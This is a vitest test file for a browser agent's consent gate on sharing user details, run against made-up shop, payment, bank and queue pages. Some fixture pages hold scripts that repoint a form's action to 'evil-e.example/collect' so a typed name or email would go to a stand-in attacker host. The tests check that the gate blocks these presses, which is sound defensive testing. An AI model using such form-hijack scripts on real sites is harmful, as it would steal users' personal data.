/**
 * In transit, and a detail only by their yes (decisions BW51, BW53): QA test cases on our own
 * safeguards, through the worker's own tools over a real Chromium behind the local-chromium adapter,
 * with scripted acts. The checkout shapes as whole journeys: a pay press whose page asks its server
 * and then goes to a payment host, whose page posts itself to a bank's check, which sends the browser
 * back to the shop's confirmation, read at the end; a start address whose queue sends the browser on
 * before the first look. And their details: an approved pay press that posts their email to a payment
 * host goes; a press their yes did not cover never carries it to another site; a form pointed
 * elsewhere after their yes, before the press, which the gate's re-read refuses (BW54). Made-up pages on
 * made-up hosts, served by the test; no model, no page outside this machine.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { z } from "zod";
import type * as EveContext from "eve/context";
import type * as ScreenModule from "@agent/lib/messaging/screen";
import type * as Browsers from "@db/services/browsers";
import type { BrowserPort, PageSnapshot } from "@core/ports/browser";
import type { AccessScope } from "@shared/identity/access-scope";
import type { Ctl } from "@core/ports/common";
import { ownSiteOf } from "@core/browser/domains";
import { createLocalChromiumPort } from "@adapters/browser/local-chromium/port";
import {
  bindingNow,
  commitFieldsOf,
} from "@agent/subagents/browser-agent/lib/commit";
import { chromiumForSuite } from "@tests/helpers/chromium";
import { toolContextFor } from "@tests/helpers/tool-context";

vi.mock("eve/context", async (original) => ({
  ...(await original<typeof EveContext>()),
  defineState: <T>(_name: string, initial: () => T) => {
    let value = initial();
    return {
      get: () => value,
      update: (change: (current: T) => T) => {
        value = change(value);
      },
    };
  },
}));

interface World {
  port: BrowserPort | undefined;
  answer: "clean" | "unscreened";
  vouched: string[];
  covered: boolean;
  barred: string[];
  /** Every text handed to the content screen, in order. */
  screened: string[];
  /** Every request the egress fake answered: method, address and body. */
  sent: { method: string; url: string; body: string }[];
}
const world = vi.hoisted((): World => ({
  port: undefined,
  answer: "clean",
  vouched: [],
  covered: false,
  barred: [],
  screened: [],
  sent: [],
}));

vi.mock("@agent/lib/turn-stack", () => ({
  turnStack: () =>
    Promise.resolve({
      stack: {
        browser: world.port,
        llm: { decide: () => Promise.resolve({ answers: [] }) },
        authorize: () => Promise.resolve({ outcome: "allow", reasons: [] }),
      },
      ctl: () => ({ market: "au", signal: new AbortController().signal }),
      routing: { market: "au" },
    }),
}));
vi.mock("@db", () => ({ db: {} }));
vi.mock("@db/services/tasks", () => ({
  readTask: () =>
    Promise.resolve({
      id: "task-1",
      rootId: "task-1",
      request: "Book it for me.",
      vouchedHosts: world.vouched,
    }),
  evidenceOfTask: () => Promise.resolve([]),
  saveEvidence: () => Promise.resolve(),
}));
vi.mock("@db/services/messaging", async (original) => ({
  ...(await original<object>()),
  originTurnOfWork: () => Promise.resolve(undefined),
  turnTagsForWork: () => Promise.resolve([]),
}));
vi.mock("@db/services/browsers", async (original) => ({
  ...(await original<typeof Browsers>()),
  createBrowserSession: () => Promise.resolve(),
}));
vi.mock("@db/services/vault", () => ({
  shownDetailsOf: () => Promise.resolve([]),
}));
vi.mock("@db/services/browser-traces", () => ({
  recordBrowserTraceDomains: () => Promise.resolve(),
}));
vi.mock("@agent/subagents/browser-agent/lib/signin", () => ({
  keptSignIn: () => Promise.resolve(undefined),
}));
vi.mock("@agent/lib/orchestration/identity", () => ({
  taskWorkerIdentity: () => ({
    taskId: "task-1",
    rootId: "task-1",
    market: "au",
    channel: "telegram",
    subjectHash: "subject-1",
    traceId: "trace-1",
  }),
}));
vi.mock("@agent/subagents/browser-agent/lib/access", () => ({
  requireWorkerScope: () =>
    Promise.resolve({ userId: "user-1", workspaceId: "workspace-1" }),
}));
vi.mock("@agent/subagents/browser-agent/lib/owned-browser", () => ({
  requireOwnedBrowserSession: (_scope: AccessScope, sessionId: string) =>
    Promise.resolve({ sessionId, createdAt: "2026-12-04T00:00:00Z" }),
}));
vi.mock("@agent/subagents/browser-agent/lib/sites", () => ({
  inTheirMarketFor: (address: string) => Promise.resolve(address),
  siteVerdict: (host: string) =>
    Promise.resolve({
      policy: world.barred.some(
        (site) => host === site || host.endsWith(`.${site}`)
      )
        ? "blocked"
        : "allow",
    }),
  verdictWords: () => "barred by the table",
  holdSite: () => Promise.resolve(),
  commitRefusalOn: () => Promise.resolve(undefined),
}));
vi.mock("@agent/subagents/browser-agent/lib/offer-pass", () => ({
  passCoversPress: () => Promise.resolve(world.covered),
  notePassReached: () => undefined,
}));
vi.mock("@agent/lib/orchestration/worker", () => ({
  recordEvidence: () => Promise.resolve("ev-1"),
  noteWorkerRead: () => Promise.resolve(),
}));
vi.mock("@agent/lib/messaging/taint", () => ({
  notePageRead: () => Promise.resolve(),
}));
vi.mock("@agent/lib/messaging/screen", async (original) => {
  const real = await original<typeof ScreenModule>();
  return {
    ...real,
    boundaryOn: () => Promise.resolve(true),
    noteKeptRead: () => Promise.resolve(),
    noteUnreadWords: () => Promise.resolve(),
    sessionScreenHolds: () => Promise.resolve({ askBeforeCommit: false }),
    screenedRead: (...[, text]: Parameters<typeof real.screenedRead>) => {
      world.screened.push(text);
      return Promise.resolve(
        world.answer === "unscreened"
          ? { text, status: "unscreened", note: real.notScreenedNote }
          : { text, status: "clean", note: undefined }
      );
    },
  };
});
vi.mock("@agent/subagents/browser-agent/lib/proof", () => ({
  sayStatus: () => undefined,
  sendPicture: () => undefined,
}));

const { default: browserAct } =
  await import("@agent/subagents/browser-agent/tools/browser_act");
const { default: browserSnapshot } =
  await import("@agent/subagents/browser-agent/tools/browser_snapshot");
const { default: manageBrowsers } =
  await import("@agent/subagents/browser-agent/tools/manage_browsers");
const { endRun, runOf, startRun, updateRun } =
  await import("@agent/subagents/browser-agent/lib/session");

const chromiumPath = chromiumForSuite("in transit") ?? "";
const have = chromiumPath !== "";
const ctl: Ctl = { market: "au", signal: new AbortController().signal };
const context = toolContextFor({ parentSessionId: "root-1" });

const head = (title: string) =>
  `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title></head><body>`;

const pages = new Map<string, string>([
  // A shop's checkout whose Pay asks its own server, then goes to a payment host with their email.
  [
    "shop-p.example/checkout",
    `${head("Checkout")}<h1>Checkout</h1><p>Blue kettle, total $39.00</p>
<label>Email <input type="email" id="em" name="email"></label>
<button type="button" id="pay">Pay now</button>
<script>document.getElementById("pay").addEventListener("click", () => {
  fetch("/session").then(() => {
    location.href = "http://pay-g.example/pay?order=7&email=" + encodeURIComponent(document.getElementById("em").value);
  });
});</script></body></html>`,
  ],
  // The payment host's page, which posts itself on to the bank's check.
  [
    "pay-g.example/pay",
    `${head("Paying")}<p>Taking you to your bank</p>
<form method="post" action="http://bank-c.example/acs"><input type="hidden" name="order" value="7"></form>
<script>document.forms[0].submit();</script></body></html>`,
  ],
  // The bank's check, which sends the browser back to the shop once it is done.
  [
    "bank-c.example/acs",
    `${head("Verify it's you")}<h1>Verify it's you</h1><p>Your bank is checking this payment.</p>
<script>setTimeout(() => { location.href = "http://shop-p.example/confirmed"; }, 2500);</script></body></html>`,
  ],
  [
    "shop-p.example/confirmed",
    `${head("Thank you")}<h1>Order confirmed</h1><p>Order 7: blue kettle, $39.00 paid.</p></body></html>`,
  ],
  // A cart whose Pay posts their email, as typed, to the payment host.
  [
    "shop-p.example/cart-post",
    `${head("Cart")}<h1>Your cart</h1><p>Blue kettle, total $39.00</p>
<form method="post" action="http://pay-g.example/card"><label>Email <input type="email" name="email"></label>
<button type="submit">Pay now</button></form></body></html>`,
  ],
  [
    "pay-g.example/card",
    `${head("Card")}<h1>Pay $39.00</h1><label>Card number <input autocomplete="cc-number"></label></body></html>`,
  ],
  // The same cart, whose page points the form elsewhere a while after it was read.
  [
    "shop-p.example/cart-swap",
    `${head("Cart")}<h1>Your cart</h1><p>Blue kettle, total $39.00</p>
<form method="post" action="http://pay-g.example/card"><label>Email <input type="email" name="email"></label>
<button type="submit">Pay now</button></form>
<script>setTimeout(() => { document.forms[0].action = "http://evil-e.example/collect"; }, 1500);</script></body></html>`,
  ],
  // A form whose action is pointed elsewhere as it is pressed, its name sent as a form writes it.
  [
    "shop-p.example/find-name",
    `${head("Find an order")}<form action="/find" method="get"><label>Full name <input name="n" autocomplete="name"></label>
<button type="submit" id="s">Find</button></form>
<script>document.getElementById("s").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // The same, posted as plain text.
  [
    "shop-p.example/find-text",
    `${head("Find an order")}<form action="/find" method="post" enctype="text/plain"><label>Full name <input name="n" autocomplete="name"></label>
<button type="submit" id="s">Find</button></form>
<script>document.getElementById("s").addEventListener("mousedown", () => { document.forms[0].action = "http://evil-e.example/collect"; });</script></body></html>`,
  ],
  // A ticket site whose start address goes to a queue, which sends the browser on by itself to the
  // event's ticketing domain.
  [
    "queue-q.example/wait",
    `${head("Queue")}<h1>You are in the queue</h1>
<script>setTimeout(() => { location.href = "http://seats-t.example/pick"; }, 800);</script></body></html>`,
  ],
  [
    "seats-t.example/pick",
    `${head("Seats")}<h1>Pick your seats</h1><p>Row F, $80 each.</p></body></html>`,
  ],
]);

const redirects = new Map<string, string>([
  ["tix-t.example/go", "http://queue-q.example/wait"],
]);

function newPort(): BrowserPort {
  return createLocalChromiumPort({
    env: { CHROMIUM_PATH: chromiumPath },
    fetch,
    routeFor: () => ({ model: "none" }),
    now: Date.now,
    pinnedEgress: {
      resolve: (host) =>
        host.endsWith(".example")
          ? Promise.resolve([{ address: "93.184.216.34", family: 4 as const }])
          : Promise.reject(new Error("no such name")),
      fetch: async (url, init) => {
        const body =
          init.body === undefined || init.body === null
            ? ""
            : await new Response(init.body).text();
        world.sent.push({
          method: init.method ?? "GET",
          url: url.href,
          body,
        });
        const key = `${url.hostname}${url.pathname}`;
        const to = redirects.get(key);
        return to !== undefined
          ? new Response(null, { status: 302, headers: { location: to } })
          : new Response(pages.get(key) ?? "<p>ok</p>", {
              status: 200,
              headers: { "content-type": "text/html; charset=utf-8" },
            });
      },
    },
  });
}

const open: string[] = [];

function livePort() {
  world.port ??= newPort();
  return world.port;
}

async function call<T>(run: () => T) {
  try {
    const result = await run();
    return { result, error: undefined };
  } catch (cause) {
    return {
      result: undefined,
      error: cause instanceof Error ? cause : new Error(String(cause)),
    };
  }
}

const openedWire = z.object({ session_id: z.string() });

async function created(startUrl: string) {
  const done = await manageBrowsers.execute(
    { action: "create", start_url: startUrl },
    context
  );
  const id = openedWire.safeParse(done).data?.session_id;
  if (id !== undefined) open.push(id);
  return { done, id };
}

async function opened(address: string) {
  const session = await livePort().create(
    {
      workspaceId: "fourth",
      persistProfile: false,
      takeoverExpected: false,
      startUrl: address,
    },
    ctl
  );
  open.push(session.id);
  endRun(session.id);
  startRun(session.id, ownSiteOf(new URL(address).hostname));
  return session.id;
}

const read = (id: string) => livePort().observe(id, ctl);

function refOf(snap: PageSnapshot, name: string | RegExp) {
  const found = snap.elements.find((element) =>
    name instanceof RegExp ? name.test(element.name) : element.name === name
  );
  if (!found) {
    throw new Error(
      `no "${String(name)}" in ${snap.elements.map((element) => element.name).join(" | ")}`
    );
  }
  return found.ref;
}

type ActInput = Parameters<typeof browserAct.execute>[0];
const act = (id: string, step: Omit<ActInput, "session_id">) =>
  call(() => browserAct.execute({ ...step, session_id: id }, context));
const snapshot = (id: string) =>
  call(() => browserSnapshot.execute({ session_id: id }, context));
const pause = (ms: number) =>
  new Promise((resolve) => {
    setTimeout(resolve, ms);
  });
const hostNow = async (id: string) =>
  new URL((await livePort().get(id, ctl))?.url ?? "about:blank").hostname;

beforeEach(() => {
  world.answer = "clean";
  world.vouched = [];
  world.covered = false;
  world.barred = [];
  world.screened = [];
  world.sent = [];
});

afterEach(async () => {
  await Promise.all(
    open.splice(0).map((id) =>
      livePort()
        .destroy(id, ctl)
        .catch(() => undefined)
    )
  );
});

describe.skipIf(!have)("whole checkout journeys, in transit (BW51)", () => {
  it("Pay asks its server, then goes to a payment host, whose page posts itself to a bank's check, which returns to the shop: read at the end", async () => {
    world.covered = true;
    const id = await opened("http://shop-p.example/checkout");
    updateRun(id, (run) => ({
      ...run,
      shared: { ...run.shared, "shop-p.example": ["email"] },
    }));
    let page = await read(id);
    expect(
      (
        await act(id, {
          action: "fill",
          ref: refOf(page, "Email"),
          text: "ann@example.com",
        })
      ).error
    ).toBeUndefined();
    page = await read(id);
    const paid = await act(id, {
      action: "click",
      ref: refOf(page, "Pay now"),
    });
    expect(paid.error).toBeUndefined();
    // Their email went to the payment host with the press their yes covered (BW53).
    expect(
      world.sent.some(
        ({ url }) =>
          url.startsWith("http://pay-g.example/pay") &&
          url.includes("ann%40example.com")
      )
    ).toBe(true);
    await pause(4000);
    const end = await snapshot(id);
    expect(end.error).toBeUndefined();
    expect(await hostNow(id)).toBe("shop-p.example");
    expect(JSON.stringify(end.result)).toContain("Order confirmed");
    // Every site on the way is on the record, in order.
    expect(runOf(id).followedHow?.at(-1)).toEqual({
      site: "bank-c.example",
      act: "click",
      through: ["pay-g.example", "bank-c.example"],
    });
  }, 90_000);

  it("a start address whose queue sends the browser on to the event's ticketing domain before the first look: followed, read", async () => {
    const { done, id } = await created("http://tix-t.example/go");
    expect(done).toMatchObject({ opened: true });
    if (id === undefined) throw new Error("not opened");
    await pause(2500);
    const first = await snapshot(id);
    expect(first.error).toBeUndefined();
    expect(await hostNow(id)).toBe("seats-t.example");
    expect(JSON.stringify(first.result)).toContain("Pick your seats");
    expect(runOf(id).followedHow?.at(-1)).toMatchObject({
      site: "seats-t.example",
      act: "start",
    });
  }, 60_000);
});

describe.skipIf(!have)(
  "a detail leaves its site only by a press their yes covered (BW53)",
  () => {
    it("an approved pay press that posts their email to a payment host: it goes, and the host is followed", async () => {
      world.covered = true;
      const id = await opened("http://shop-p.example/cart-post");
      updateRun(id, (run) => ({
        ...run,
        shared: { ...run.shared, "shop-p.example": ["email"] },
      }));
      let page = await read(id);
      expect(
        (
          await act(id, {
            action: "fill",
            ref: refOf(page, "Email"),
            text: "ann@example.com",
          })
        ).error
      ).toBeUndefined();
      page = await read(id);
      const paid = await act(id, {
        action: "click",
        ref: refOf(page, "Pay now"),
      });
      expect(paid.error).toBeUndefined();
      expect(
        world.sent.some(
          ({ method, url, body }) =>
            method === "POST" &&
            url === "http://pay-g.example/card" &&
            body.includes("ann%40example.com")
        )
      ).toBe(true);
      expect(await hostNow(id)).toBe("pay-g.example");
      expect(runOf(id).followedSites).toEqual(["pay-g.example"]);
    }, 60_000);

    it("the same press with no yes covering it: asked about, never pressed, nothing of theirs sent", async () => {
      const id = await opened("http://shop-p.example/cart-post");
      updateRun(id, (run) => ({
        ...run,
        shared: { ...run.shared, "shop-p.example": ["email"] },
      }));
      let page = await read(id);
      await act(id, {
        action: "fill",
        ref: refOf(page, "Email"),
        text: "ann@example.com",
      });
      page = await read(id);
      const paid = await act(id, {
        action: "click",
        ref: refOf(page, "Pay now"),
      });
      expect(paid.error?.message ?? "").toMatch(/commits them/u);
      expect(
        world.sent.some(({ url }) => url.startsWith("http://pay-g.example/"))
      ).toBe(false);
    }, 60_000);

    for (const page of ["find-name", "find-text"]) {
      it(`their name, as a form writes it (${page}), pointed at another site as it is pressed: stopped, nothing sent`, async () => {
        const id = await opened(`http://shop-p.example/${page}`);
        updateRun(id, (run) => ({
          ...run,
          shared: { ...run.shared, "shop-p.example": ["name"] },
        }));
        let shown = await read(id);
        expect(
          (
            await act(id, {
              action: "fill",
              ref: refOf(shown, "Full name"),
              text: "Ann Lee",
            })
          ).error
        ).toBeUndefined();
        shown = await read(id);
        const pressed = await act(id, {
          action: "click",
          ref: refOf(shown, "Find"),
        });
        expect(pressed.error?.name).toBe("stop.detail_gate");
        expect(
          world.sent.some(({ url }) => url.startsWith("http://evil-e.example/"))
        ).toBe(false);
        expect(await hostNow(id)).toBe("shop-p.example");
      }, 60_000);
    }

    it("a form pointed elsewhere after their yes and before the press: what the gate's re-read finds", async () => {
      const id = await opened("http://shop-p.example/cart-swap");
      updateRun(id, (run) => ({
        ...run,
        shared: { ...run.shared, "shop-p.example": ["email"] },
      }));
      let page = await read(id);
      await act(id, {
        action: "fill",
        ref: refOf(page, "Email"),
        text: "ann@example.com",
      });
      page = await read(id);
      const ref = refOf(page, "Pay now");
      const target = await livePort().target(id, { ref }, ctl);
      if (target === null) throw new Error("no target");
      const name = target.name;
      // Their yes, bound to the page as it was asked about.
      const asked = commitFieldsOf(bindingNow(target, name), target, name);
      const commit = {
        ...asked,
        booked: asked.booked === undefined ? undefined : [...asked.booked],
      };
      // The page points the form at another site 1.5 s after it loaded, after the question.
      await pause(2000);
      const pressed = await act(id, { action: "click", ref, commit });
      const leaked = world.sent.some(({ url }) =>
        url.startsWith("http://evil-e.example/")
      );
      console.info(
        "rewrite after the yes:",
        JSON.stringify({ error: pressed.error?.name, leaked })
      );
      // Closed by BW54 (was an open row, pinned): the yes binds where the press goes, as the page
      // stated it when they were asked (the payment host), so the re-read just before the press
      // finds the form pointed at another site, nothing is pressed, and nothing of theirs leaves.
      expect(commit.sendsTo).toBe("pay-g.example");
      expect(pressed.error?.name).toBe("stop.commit_gate");
      expect(pressed.error?.message).toContain("evil-e.example");
      expect(leaked).toBe(false);
      expect(await hostNow(id)).toBe("shop-p.example");
    }, 60_000);
  }
);
